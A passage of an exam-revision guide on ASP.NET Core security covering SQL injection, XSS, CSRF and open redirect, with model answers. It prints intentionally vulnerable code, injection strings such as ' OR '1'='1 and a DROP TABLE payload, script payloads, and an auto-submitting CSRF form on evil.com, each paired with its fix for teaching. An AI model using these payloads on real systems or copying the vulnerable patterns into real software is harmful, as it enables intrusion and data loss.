- For each fix, name the attack it stops: (a) `HttpOnly` cookie (b) `SameSite=Strict` cookie (c) a least-privilege database user (d) checking `Url.IsLocalUrl`.
  <details><summary>Answer</summary>(a) limits the damage of XSS (script can't read the cookie) (b) CSRF (cookie isn't sent on cross-site requests) (c) limits the damage of SQL injection (can't DROP tables) (d) open redirect.</details>

---

## 6. SQL injection ⏳

> **Exam:** ✅. 2078 A2 (part, program showing it), 2078 B10 (preventing, with example), 2079 B5 (part, problems that lead to it), 2080 B7 (how it occurs, scenario). **Most asked security topic.** Learn the vulnerable code, the `' OR '1'='1` trace, and the parameterised and EF Core fixes.

### Concepts

#### What it is

SQL injection happens when **user input is pasted into SQL text**, so the input can change the meaning of the query.

#### The vulnerable login (ADO.NET, Unit 5)

```csharp
public bool Login(string name, string pass)
{
    string sql = "SELECT COUNT(*) FROM Users WHERE Name='" + name + "' AND Pass='" + pass + "'";
    using (SqlConnection con = new SqlConnection(connectionString))
    {
        con.Open();
        SqlCommand cmd = new SqlCommand(sql, con);
        int count = (int)cmd.ExecuteScalar();
        return count > 0;
    }
}
```

**Seen when run** (same code against SQLite, users `admin/secret` and `ram/ram123`):

```
name=admin        pass=wrong          → SELECT COUNT(*) FROM Users WHERE Name='admin' AND Pass='wrong'               => rejected
name=' OR '1'='1  pass=' OR '1'='1    → SELECT COUNT(*) FROM Users WHERE Name='' OR '1'='1' AND Pass='' OR '1'='1'  => LOGGED IN
name=admin'--     pass=anything       → SELECT COUNT(*) FROM Users WHERE Name='admin'--' AND Pass='anything'        => LOGGED IN
```

**Trace of input 3, step by step:**

1. The attacker types `admin'--` as the name.
2. The first `'` they typed **closes** the string the programmer opened.
3. `--` starts an SQL **comment**, so `' AND Pass='anything'` is ignored.
4. The query is now `WHERE Name='admin'`: logged in as admin, no password.

Worse inputs: `'; DROP TABLE Students;--` (on servers that allow several statements, such as SQL Server), or `' UNION SELECT ...` to read other tables.

#### Problems that lead to it (2079 B5)

| Problem | Why it matters |
|---|---|
| String concatenation / interpolation to build SQL | the root cause |
| No input validation | anything reaches the query |
| DB account with too many rights (`sa`, `db_owner`) | injection can drop tables |
| Detailed error messages shown to users | attacker learns table/column names |
| Dynamic SQL inside stored procedures (`EXEC(@sql)`) | the procedure is injectable too |
| Plain-text passwords in the table | one injection leaks every password |

#### Fix 1: parameterised query

```csharp
public bool Login(string name, string passHash)
{
    string sql = "SELECT COUNT(*) FROM Users WHERE Name=@n AND Pass=@p";
    using (SqlConnection con = new SqlConnection(connectionString))
    {
        con.Open();
        SqlCommand cmd = new SqlCommand(sql, con);
        cmd.Parameters.AddWithValue("@n", name);       // sent separately, as DATA
        cmd.Parameters.AddWithValue("@p", passHash);
        int count = (int)cmd.ExecuteScalar();
        return count > 0;
    }
}
```

**Seen when run:** all three attack inputs give `rejected`; `admin/secret` still logs in. The database receives the SQL text and the values **separately**, so `' OR '1'='1` is just a strange name to compare, never SQL.

**Analogy:** concatenation is letting the customer write on the order form's instruction line; parameters give them a box that only accepts the **value**.

#### Fix 2: EF Core

```csharp
string name = "' OR '1'='1";
IQueryable<Student> query = db.Students.Where(s => s.Name == name);
```

**Seen when run:** 0 rows. `query.ToQueryString()` printed:

```
.param set @name ''' OR ''1''=''1'

SELECT "s"."Id", "s"."Age", "s"."Name"
FROM "Students" AS "s"
WHERE "s"."Name" = @name
```

EF Core LINQ always uses parameters. **But raw SQL in EF Core can still be injectable:**

| Code | Safe? | Seen when run |
|---|---|---|
| `db.Students.Where(s => s.Name == name)` | ✅ | 0 rows |
| `db.Students.FromSqlRaw("... WHERE Name = '" + name + "'")` | ❌ | **2 rows** (all students), and the compiler warned `EF1003` |
| `db.Students.FromSqlInterpolated($"... WHERE Name = {name}")` | ✅ (the `{name}` becomes a parameter) | 0 rows |
| `db.Students.FromSqlRaw("... WHERE Name = {0}", name)` | ✅ (placeholder → parameter) | |

#### Full prevention list

1. Parameterised queries (`@name` + `Parameters.AddWithValue`).
2. An ORM: EF Core LINQ, `FromSqlInterpolated` / `FromSql`.
3. Stored procedures **with parameters** (`CommandType.StoredProcedure`).
4. Validate input (type, length, allow-list for things like sort columns).
5. Least-privilege database account.
6. Generic error messages (`UseExceptionHandler`) in production.
7. Store password **hashes** (Identity does this).

**Laravel:**

| Laravel | ASP.NET Core |
|---|---|
| `DB::select("... where name = '$name'")` ❌ | concatenated `SqlCommand` ❌ |
| `DB::select('... where name = ?', [$name])` ✅ | `@n` + `Parameters.AddWithValue` ✅ |
| `User::where('name', $name)->get()` ✅ | `db.Users.Where(u => u.Name == name)` ✅ |
| `whereRaw("name = '$name'")` ❌ | `FromSqlRaw("..." + name)` ❌ |

**Exam line:** *SQL injection is an attack in which malicious input is inserted into a SQL statement built by string concatenation, changing the query's logic to bypass login, read, modify or delete data. It is prevented mainly by parameterised queries or an ORM, so input is always treated as data.*

#### Shorter syntax

| Long form | Short form |
|---|---|
| `using (SqlConnection con = new SqlConnection(cs)) { ... }` | `using SqlConnection con = new(cs);` (disposed at end of method) |
| `SqlCommand cmd = new SqlCommand(sql, con);` | `var cmd = new SqlCommand(sql, con);` |
| `FromSqlInterpolated($"...{name}")` | `FromSql($"...{name}")` (EF Core 7+) |

### Questions on this topic

**Quick checks**

1. Why does `' OR '1'='1` log in?
   <details><summary>Answer</summary>It closes the string and adds <code>OR '1'='1'</code>, a condition that's always true, so the WHERE matches every row.</details>
2. What does `--` do inside injected SQL?
   <details><summary>Answer</summary>Starts a comment, so the rest of the programmer's query (e.g. the password check) is ignored.</details>
3. Is EF Core always safe from injection?
   <details><summary>Answer</summary>LINQ and <code>FromSqlInterpolated</code>/<code>FromSql</code> are. <code>FromSqlRaw</code> or <code>ExecuteSqlRaw</code> with concatenated input is not.</details>

**Exam-style**

- **2080 B7:** How can SQL injection occur? Explain with a scenario. (5 marks)
  <details><summary>Model answer</summary>

  SQL injection occurs when an application builds a SQL statement by **joining user input into the SQL text**. Special characters in the input (`'`, `--`, `;`) then change the structure of the query.

  **Scenario:** a college login form runs:
  ```csharp
  string sql = "SELECT * FROM Users WHERE Name='" + name + "' AND Pass='" + pass + "'";
  ```
  The attacker types `admin'--` as the user name and anything as the password. The query becomes
  ```sql
  SELECT * FROM Users WHERE Name='admin'--' AND Pass='x'
  ```
  The `'` closes the string, `--` comments out the password check, so the attacker logs in as admin. Typing `' OR '1'='1` in both fields gives `WHERE Name='' OR '1'='1' AND Pass='' OR '1'='1'`, which is always true. With `'; DROP TABLE Users;--` the table could be deleted.

  **It occurs because of:** concatenated SQL, missing validation, an over-privileged DB account and detailed error messages. **Prevent** it with parameterised queries / EF Core.
  </details>

- **2078 B10:** How can SQL injection be prevented? Explain with an example. (5 marks)
  <details><summary>Model answer</summary>

  1. **Parameterised queries:** values are sent separately from the SQL, so they are never executed.
  ```csharp
  string sql = "SELECT COUNT(*) FROM Users WHERE Name=@n AND Pass=@p";
  SqlCommand cmd = new SqlCommand(sql, con);
  cmd.Parameters.AddWithValue("@n", name);
  cmd.Parameters.AddWithValue("@p", passHash);
  ```
  Input `' OR '1'='1` is now compared as a literal name and the login fails.
  2. **ORM (EF Core):** `db.Users.FirstOrDefault(u => u.Name == name)` generates `WHERE Name = @name`. For raw SQL use `FromSqlInterpolated`, never `FromSqlRaw` with `+`.
  3. **Parameterised stored procedures.**
  4. **Input validation:** type, length, allow-lists.
  5. **Least privilege:** the app's DB user can't DROP or ALTER.
  6. **Generic errors** in production, and **hashed** passwords.
  </details>

- **2079 B5 (part):** What problems lead to SQL injection? (2–3 marks)
  <details><summary>Model answer</summary>

  (1) Building SQL by **concatenating** user input; (2) **no input validation**; (3) the app connecting with an **over-privileged** database account; (4) **detailed database errors** shown to users, revealing table and column names; (5) **dynamic SQL inside stored procedures**; (6) storing **plain-text passwords**, which makes a leak worse. Example: `"... WHERE Name='" + name + "'"` with input `' OR '1'='1`.
  </details>

- **2078 A2 (part, long):** Write a program to show SQL injection. (≈5 marks of the long question)
  <details><summary>Model answer</summary>

  ```csharp
  using Microsoft.Data.SqlClient;

  class Program
  {
      static string cs = "Server=.;Database=College;Trusted_Connection=True;TrustServerCertificate=True";

      static void Main()
      {
          Console.Write("Name: ");
          string name = Console.ReadLine()!;
          Console.Write("Password: ");
          string pass = Console.ReadLine()!;

          Console.WriteLine("Unsafe: " + UnsafeLogin(name, pass));
          Console.WriteLine("Safe:   " + SafeLogin(name, pass));
      }

      static bool UnsafeLogin(string name, string pass)
      {
          string sql = "SELECT COUNT(*) FROM Users WHERE Name='" + name + "' AND Pass='" + pass + "'";
          Console.WriteLine(sql);
          using (SqlConnection con = new SqlConnection(cs))
          {
              con.Open();
              SqlCommand cmd = new SqlCommand(sql, con);
              return (int)cmd.ExecuteScalar() > 0;
          }
      }

      static bool SafeLogin(string name, string pass)
      {
          string sql = "SELECT COUNT(*) FROM Users WHERE Name=@n AND Pass=@p";
          using (SqlConnection con = new SqlConnection(cs))
          {
              con.Open();
              SqlCommand cmd = new SqlCommand(sql, con);
              cmd.Parameters.AddWithValue("@n", name);
              cmd.Parameters.AddWithValue("@p", pass);
              return (int)cmd.ExecuteScalar() > 0;
          }
      }
  }
  ```
  Entering `' OR '1'='1` for both prints the injected query and `Unsafe: True`, `Safe: False`. Explain the trace as in §6.
  </details>
  <!-- compiled with Microsoft.Data.SqlClient; not run: no SQL Server here. The same logic was run with SQLite, output shown in §6 -->

**Hard**

- With `"... WHERE Name='" + n + "' AND Pass='" + p + "'"`, is replacing every `'` with `''` in the input enough protection?
  <details><summary>Answer</summary>Not reliably. It stops the classic examples for string values, but numeric inputs (<code>WHERE Id = " + id</code>) need no quote at all (<code>1 OR 1=1</code>), and hand-made escaping breaks with other encodings or databases. Parameters are the real fix.</details>
- A page lets users sort students by any column: `"SELECT * FROM Students ORDER BY " + sortColumn`. Parameters can't be used for a column name. How do you make it safe?
  <details><summary>Answer</summary>Use an <b>allow-list</b>: <code>if (sortColumn != "Name" &amp;&amp; sortColumn != "Age") sortColumn = "Id";</code> (or a <code>switch</code> mapping to fixed strings, or EF Core <code>OrderBy</code> chosen by a switch). Never put the raw input in the SQL.</details>

---

## 7. Cross-site scripting (XSS) ⏳

> **Exam:** ✅. 2082 B9 (how ASP.NET Core defends with output encoding); the case is part of 2079 A2 (§5). Learn the three types, what Razor encodes, and why `Html.Raw` is dangerous.

### Concepts

#### What it is

XSS = the attacker gets **their JavaScript to run in another user's browser, on your site**. The browser trusts it because it came from your domain, so it can read cookies (unless `HttpOnly`), the page, and act as the user.

| Type | Where the script lives | Example |
|---|---|---|
| **Stored** (persistent) | saved in the database, shown to everyone | a comment on a notice: `<script>...</script>` |
| **Reflected** | in the URL, echoed back once | `/Student/Search?q=<script>...</script>` sent in a link |
| **DOM-based** | only in client-side JS (`innerHTML = location.hash`) | the server never sees it |

#### Razor's defence: automatic output encoding

Every `@expression` in a `.cshtml` file is **HTML-encoded** before it's written:

| Character | Becomes |
|---|---|
| `<` | `&lt;` |
| `>` | `&gt;` |
| `"` | `&quot;` |
| `'` | `&#x27;` |
| `&` | `&amp;` |

The browser **shows** `&lt;script&gt;` as the text `<script>` and doesn't run it.

```html
@model string
<p>Encoded: @Model</p>
<p>Raw: @Html.Raw(Model)</p>
```

**Seen when run** (`/Student/Comment?text=<script>alert(1)</script>`):

```html
<p>Encoded: &lt;script&gt;alert(1)&lt;/script&gt;</p>
<p>Raw: <script>alert(1)</script></p>        ← this one would run
```

And with `Ram's "best" <b>work</b> & more`:

```html
<p>Encoded: Ram&#x27;s &quot;best&quot; &lt;b&gt;work&lt;/b&gt; &amp; more</p>
```

**Encoding is not the same as validation.** It stops the input being **HTML**, but:

| Context | Encoded output, seen when run | Problem |
|---|---|---|
| `<a href="@Model">` with `javascript:alert(1)` | `<a href="javascript:alert(1)">` | nothing to encode; clicking runs the script. Validate that URLs start with `http(s)://` or `/`. |
| `<script>var x = '@Model';</script>` | `var x = 'Ram&#x27;s &quot;best&quot;...'` | HTML encoding in a JS context: shows `&#x27;` literally; use `JavaScriptEncoder` or `@Json.Serialize(Model)` |

#### Encoding in C# code

When you build HTML or JS in C# (not Razor), encode it yourself with the injected encoders from `System.Text.Encodings.Web`:

```csharp
public class StudentController : Controller
{
    private readonly HtmlEncoder _htmlEncoder;

    public StudentController(HtmlEncoder htmlEncoder)
    {
        _htmlEncoder = htmlEncoder;
    }

    public IActionResult Hello(string name)
    {
        string safe = _htmlEncoder.Encode(name);
        return Content("<p>Hello " + safe + "</p>", "text/html");
    }
}
```

Also `JavaScriptEncoder` (inside `<script>`) and `UrlEncoder` (query strings).

#### Defence checklist

1. Let Razor encode (`@value`); **never `@Html.Raw(userInput)`**.
2. Encode in code with `HtmlEncoder` / `JavaScriptEncoder` / `UrlEncoder`.
3. Validate input (length, allowed characters, URL scheme).
4. `HttpOnly` cookies (ASP.NET's auth cookie already is) so scripts can't read the session.
5. Content-Security-Policy header: `Content-Security-Policy: script-src 'self'` blocks inline scripts.
6. If users must post HTML (rich text), sanitize it with an allow-list library (e.g. HtmlSanitizer) 🙂.

**Laravel:** `{{ $comment }}` = `@Model.Comment` (encoded). `{!! $comment !!}` = `@Html.Raw(Model.Comment)` (raw). Same rule: only print raw what **you** wrote.

**Exam line:** *XSS is an attack in which malicious script is injected into pages viewed by other users. ASP.NET Core defends by output encoding: Razor HTML-encodes every `@` expression, converting `<`, `>`, `"`, `'` and `&` into entities so the browser displays the script as text instead of executing it.*

### Questions on this topic

**Quick checks**

1. Stored vs reflected XSS in one line each.
   <details><summary>Answer</summary>Stored: the script is saved (e.g. in a comment) and served to every visitor. Reflected: the script is in a link's URL and is echoed back only to whoever clicks it.</details>
2. What does `@Html.Raw(x)` do differently from `@x`?
   <details><summary>Answer</summary>It writes <code>x</code> without HTML encoding, so any tags or scripts in it become live HTML.</details>
3. Why does `HttpOnly` help against XSS?
   <details><summary>Answer</summary>JavaScript can't read an <code>HttpOnly</code> cookie (<code>document.cookie</code> doesn't show it), so an injected script can't steal the session cookie.</details>

**Exam-style**

- **2082 B9:** How does ASP.NET Core defend against XSS through output encoding? (5 marks)
  <details><summary>Model answer</summary>

  **XSS** injects a script (e.g. `<script>steal(document.cookie)</script>`) into content that other users view, so it runs in their browsers under the site's identity. It is **stored**, **reflected** or **DOM-based**.

  **Output encoding** converts characters that have meaning in HTML into harmless entities **when the data is written into the page**: `<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`, `'` → `&#x27;`, `&` → `&amp;`. The browser then displays the text instead of running it.

  **In ASP.NET Core:**
  1. **Razor encodes automatically.** `<p>@Model.Comment</p>` with the input `<script>alert(1)</script>` is sent as `<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>`, shown as plain text.
  2. **Tag helpers** (`asp-for`) encode attribute values too.
  3. `@Html.Raw(value)` **switches encoding off**; never use it with user input.
  4. In C#, inject `HtmlEncoder`, `JavaScriptEncoder` or `UrlEncoder` and call `.Encode(value)` for the right context.

  Supporting measures: input validation, `HttpOnly` cookies, a Content-Security-Policy header, and sanitizing any HTML users are allowed to post.
  </details>

**Hard**

- Which lines are unsafe when `Model.Input` comes from a user? `1. <p>@Model.Input</p>` `2. <p>@Html.Raw(Model.Input)</p>` `3. <a href="@Model.Input">Visit</a>`
  <details><summary>Answer</summary>Line 1 is safe (encoded). Line 2 is unsafe (raw HTML). Line 3 is unsafe for <code>javascript:alert(1)</code>: there are no characters to encode, and we saw it rendered unchanged; validate the URL scheme.</details>

---

## 8. Cross-site request forgery (CSRF) ⏳

> **Exam:** 👍. 2080 B12 (short note). Learn the bank example, why it works (cookies are automatic), and the anti-forgery token.

### Concepts

#### How the attack works

1. Ram logs in to `college.edu`. The browser now holds its login cookie.
2. In another tab, Ram opens `evil.com`. It contains:

```html
<form action="https://college.edu/Student/Delete" method="post" id="f">
    <input type="hidden" name="id" value="1" />
</form>
<script>document.getElementById('f').submit();</script>
```

3. The browser sends the POST **with college.edu's cookie attached automatically**.
4. The server sees a valid logged-in Ram and deletes student 1. Ram never clicked anything.

The attacker can't **read** the response; they can only make the browser **send** a request. So CSRF targets actions that **change** data.

#### The defence: anti-forgery token

You already saw it. The form tag helper in your `learning` app's Create view adds a hidden field you never wrote:

```html
<form method="post" action="/Student/Create">
    <input name="name" />
    <button type="submit">Save</button>
<input name="__RequestVerificationToken" type="hidden" value="CfDJ8FI3rbp-sSJOt8cSwkB..." /></form>
```

How it works:

| Step | |
|---|---|
| GET the form | server sends a random token in the hidden field **and** a matching value in a cookie (`.AspNetCore.Antiforgery.xxxx`) |
| POST the form | browser sends both back |
| `[ValidateAntiForgeryToken]` | checks the field matches the cookie (and the logged-in user) |
| evil.com's form | its page **can't read** college.edu's HTML, so it can't know the field value → request rejected |

```csharp
[HttpPost]
[ValidateAntiForgeryToken]
public IActionResult Create(Student student) { ... }
```

**Seen when run** (logged in as ram, same cookies in every request):

```
POST /Student/Create  name=Hari                                    → 400 Bad Request
POST /Student/Create  name=Hari + __RequestVerificationToken=...   → 200 "Created Hari by ram"
POST /Student/CreateNoCheck  name=Evil   (no attribute)            → 200 "Created (no token check) Evil"
```

The last line is the point: **without the attribute, ASP.NET MVC accepts the forged POST.** The token in the form does nothing unless the action checks it.

| Way to check | Scope |
|---|---|
| `[ValidateAntiForgeryToken]` | one action (or controller) |
| `[AutoValidateAntiforgeryToken]` | every unsafe method (POST/PUT/DELETE), skips GET |
| `builder.Services.AddControllersWithViews(o => o.Filters.Add(new AutoValidateAntiforgeryTokenAttribute()));` | the whole app (Laravel's behaviour) |
| `[IgnoreAntiforgeryToken]` | switch off for one action |

In a form without tag helpers: `@Html.AntiForgeryToken()`.

#### Other defences

- **`SameSite` cookies:** `Lax` (the default for the auth cookie) or `Strict` stops the browser sending the cookie on cross-site POSTs.
- **Never change data on GET.** `GET /Student/Delete/1` can be triggered by an `<img src>`; that's why Delete is `[HttpPost]` (Unit 4 §8).
- **Token-based APIs** (JWT in an `Authorization` header) are mostly immune: the browser doesn't attach that header automatically.

**Laravel:** `@csrf` in Blade = the form tag helper's hidden field. Laravel's `VerifyCsrfToken` middleware checks **every** POST automatically (failure: 419 Page Expired); ASP.NET Core MVC only checks where you put the attribute (failure: 400), unless you add the global filter.

**Exam line:** *CSRF is an attack that tricks an authenticated user's browser into sending an unwanted state-changing request to a site where they are logged in, exploiting the fact that cookies are sent automatically. ASP.NET Core prevents it with anti-forgery tokens: tag helpers add a hidden `__RequestVerificationToken` to forms and `[ValidateAntiForgeryToken]` rejects requests without a valid token.*

### Questions on this topic

**Quick checks**

1. Why can't `evil.com` just copy the token into its fake form?
   <details><summary>Answer</summary>The token is in college.edu's page, and the browser's same-origin policy stops evil.com's script from reading that page. Without the value, the check fails.</details>
2. The form has the hidden token but the action has no attribute. Is it protected?
   <details><summary>Answer</summary>No. We saw a POST without any token succeed against the action without <code>[ValidateAntiForgeryToken]</code>.</details>

**Exam-style**

- **2080 B12:** Write a short note on cross-site request forgery. (5 marks)
  <details><summary>Model answer</summary>

  **CSRF** (cross-site request forgery, "one-click attack") makes a **logged-in user's browser** send a request the user didn't intend. It works because the browser attaches the site's cookies to every request to that site, even one started by another site.

  **Example:** Ram is logged in to his bank. He opens a malicious page with a hidden form that auto-submits `POST https://bank.com/transfer` with `to=attacker&amount=5000`. The bank receives Ram's cookie, treats it as Ram's request and transfers the money.

  **Prevention in ASP.NET Core:**
  1. **Anti-forgery token (synchronizer token):** the `<form asp-action>` tag helper (or `@Html.AntiForgeryToken()`) adds a hidden `__RequestVerificationToken` and a matching cookie. The action is marked:
  ```csharp
  [HttpPost]
  [ValidateAntiForgeryToken]
  public IActionResult Transfer(int amount) { ... }
  ```
  A request without a valid token gets 400 Bad Request. The attacker can't read the token from another origin.
  2. `[AutoValidateAntiforgeryToken]` globally for all POST/PUT/DELETE.
  3. `SameSite=Lax/Strict` cookies.
  4. Never change state with GET; re-authenticate for sensitive actions.
  </details>

**Hard**

- A bank uses `GET /transfer?to=ram&amount=5000`. Show a one-line CSRF attack. Does adding `[ValidateAntiForgeryToken]` to that GET action fix it properly?
  <details><summary>Answer</summary>Attack: <code>&lt;img src="https://bank.com/transfer?to=evil&amp;amount=5000"&gt;</code> on any page. Validating a token on GET is the wrong fix: tokens in GET URLs leak through history, logs and the Referer header. Make the action <code>[HttpPost]</code> with <code>[ValidateAntiForgeryToken]</code>, because GET must never change data.</details>

---

## 9. Open redirect ⏳

> **Exam:** ✅. 2078 B4 (part), 2078 B12, 2081 B11 (part): **three times**. Learn the `returnUrl` example and the two fixes.

### Concepts

#### Where it comes from

You saw it in §1: when an anonymous user opens a protected page, ASP.NET sends them to `/Account/Login?ReturnUrl=%2FStudent%2FCreate`. After login, the app sends them back to `ReturnUrl`. If the app redirects to **whatever** is in that parameter, an attacker can make a link that starts on your real site and ends on theirs.

#### The attack, step by step

1. Attacker emails: `https://college.edu/Account/Login?returnUrl=https://co11ege.edu/login`
2. The link really is college.edu, the padlock is green, so Ram trusts it and logs in.
3. The app does `return Redirect(returnUrl);` → Ram lands on `co11ege.edu` (a copy of the login page).
4. The fake page says "wrong password, try again". Ram types it again → the attacker has it.

#### Vulnerable vs safe

```csharp
// VULNERABLE
public IActionResult UnsafeGo(string returnUrl)
{
    return Redirect(returnUrl);
}

// SAFE 1: check, then fall back
public IActionResult SafeGo(string returnUrl)
{
    if (Url.IsLocalUrl(returnUrl))
    {
        return Redirect(returnUrl);
    }
    return RedirectToAction("Index", "Home");
}

// SAFE 2: LocalRedirect refuses non-local URLs
public IActionResult LocalGo(string returnUrl)
{
    return LocalRedirect(returnUrl);
}
```

**Seen when run:**

| Request | Result |
|---|---|
| `UnsafeGo?returnUrl=http://evil.com/login` | `302 Location: http://evil.com/login` ❌ |
| `SafeGo?returnUrl=http://evil.com/login` | `302 Location: /` (home) ✅ |
| `SafeGo?returnUrl=/Student/Index` | `302 Location: /Student/Index` ✅ |
| `LocalGo?returnUrl=http://evil.com/login` | `500`: `InvalidOperationException: The supplied URL is not local.` |
| `LocalGo?returnUrl=//evil.com` | `500` (protocol-relative URL is also rejected) |
| `LocalGo?returnUrl=/Student/Index` | `302 Location: /Student/Index` ✅ |

`Url.IsLocalUrl` is the friendlier one (you choose the fallback). `LocalRedirect` is a safety net: it **throws**, so the user sees an error page rather than the phishing site.

A **local URL** starts with `/` (but not `//` or `/\`) or `~/`. Anything with a host (`http://...`, `//host`) is not local.

**Laravel:** `redirect()->intended('/home')` stores the intended URL in the **session** (set by the `auth` middleware), not in a query parameter, so this attack doesn't arise by default. `redirect($request->input('next'))` would be vulnerable in exactly the same way.

**Exam line:** *An open redirect is a vulnerability where an application redirects to a URL taken from the request (e.g. `returnUrl`) without validating it, letting an attacker use the trusted site's link to send users to a malicious site. ASP.NET Core prevents it with `Url.IsLocalUrl()` checks or `LocalRedirect()`.*

### Questions on this topic

**Quick checks**

1. Why does the attacker bother starting the link on the real site?
   <details><summary>Answer</summary>Users (and spam filters) trust the real domain. The redirect borrows that trust for the phishing page.</details>
2. What's the difference in behaviour between `Url.IsLocalUrl` + fallback and `LocalRedirect` for an external URL?
   <details><summary>Answer</summary><code>IsLocalUrl</code> returns false and you redirect somewhere safe (we got <code>/</code>). <code>LocalRedirect</code> throws <code>InvalidOperationException</code> (we got a 500).</details>

**Exam-style**

- **2081 B11 (part):** What is an open redirect attack? (2–3 marks)
  <details><summary>Model answer</summary>

  An open redirect attack exploits an app that redirects to a URL supplied in the request without validation. The attacker sends a link such as `https://bank.com/login?returnUrl=https://bannk.com/login`. Because the link begins on the genuine site, the victim trusts it; after a real login the app redirects to the attacker's look-alike site, which asks for the password again or serves malware. It is used for **phishing**. Prevention: only redirect to local URLs (`Url.IsLocalUrl(returnUrl)` or `LocalRedirect(returnUrl)`), or use an allow-list of domains.
  </details>

- **2078 B12** (and **2078 B4, part**): Explain open redirect attacks and how to prevent them in ASP.NET Core. (5 marks)
  <details><summary>Model answer</summary>

  **What:** an app redirects to a URL from a query string or form (`returnUrl`) without checking it, so an attacker can craft a trusted-looking link that ends on a malicious site.

  **Scenario:** ASP.NET Core sends unauthenticated users to `/Account/Login?ReturnUrl=...`. The attacker emails `https://college.edu/Account/Login?returnUrl=https://co11ege.edu/login`. After login, `Redirect(returnUrl)` sends the student to the fake site, which shows "invalid password" and captures the password typed again.

  **Prevention:**
  ```csharp
  [HttpPost]
  public async Task<IActionResult> Login(LoginModel model, string? returnUrl)
  {
      // ... sign in ...
      if (Url.IsLocalUrl(returnUrl))
          return Redirect(returnUrl);
      return RedirectToAction("Index", "Home");
  }
  ```
  or `return LocalRedirect(returnUrl);`, which throws `InvalidOperationException` for a non-local URL. A local URL starts with `/` or `~/` and has no host. Also: allow-list trusted domains if external redirects are needed, and show a "you are leaving this site" page.
  </details>

**Hard**

- A developer "fixes" the redirect with `if (returnUrl.StartsWith("/")) return Redirect(returnUrl);`. Give an input that still escapes.
  <details><summary>Answer</summary><code>//evil.com/login</code> starts with <code>/</code> but browsers read it as a protocol-relative URL to evil.com. (<code>/\evil.com</code> also works in some browsers.) <code>Url.IsLocalUrl</code> rejects both; we saw <code>LocalRedirect</code> refuse <code>//evil.com</code>.</details>

---

## 10. Past questions, year by year

Full theory: [1-guide.md](1-guide.md). The last column says where it's answered **in this file**.

| Year | Q | Type | Question | Here |
|---|---|---|---|---|
| **2082** | B9 | Short | How ASP.NET Core defends against XSS through output encoding. | §7 |
| 2082 | B12 (part) | Short | Code so that an admin role can create, update and delete any article. | §4 |
| **2081** | B8 (part) | Short | Roles vs policies. | §3 |
| 2081 | B11 (part) | Short | Open redirect attacks. | §9 |
| **2080** | B7 | Short | How SQL injection can occur, with a scenario. | §6 |
| 2080 | B8 (part) | Short | Define claim and policy for authorization. | §3 |
| 2080 | B12 | Short note | Cross-site request forgery. | §8 |
| **2079** | A2 (part) | Long | Vulnerabilities in web apps. XSS attack case. | §5 (and §7) |
| 2079 | B4 | Short | Assigning roles, claims and policies, with example. | §3 |
| 2079 | B5 (part) | Short | Problems that lead to SQL injection. | §6 |
| **2078** | A2 (part) | Long | Program showing SQL injection. | §6 |
| 2078 | B4 (part) | Short | Open redirect attacks. | §9 |
| 2078 | B10 | Short | Preventing SQL injection, with example. | §6 |
| 2078 | B12 | Short | Open redirect attacks. | §9 |
| **Model** | B12 | Short | ASP.NET Core Identity: adding authentication and configuring services. | §2 |

**Most repeated:** SQL injection (4 questions, 3 years) → roles/claims/policies (3 years running) → open redirect (3 questions) → XSS (2) → CSRF, admin `[Authorize]` code, Identity (1 each).
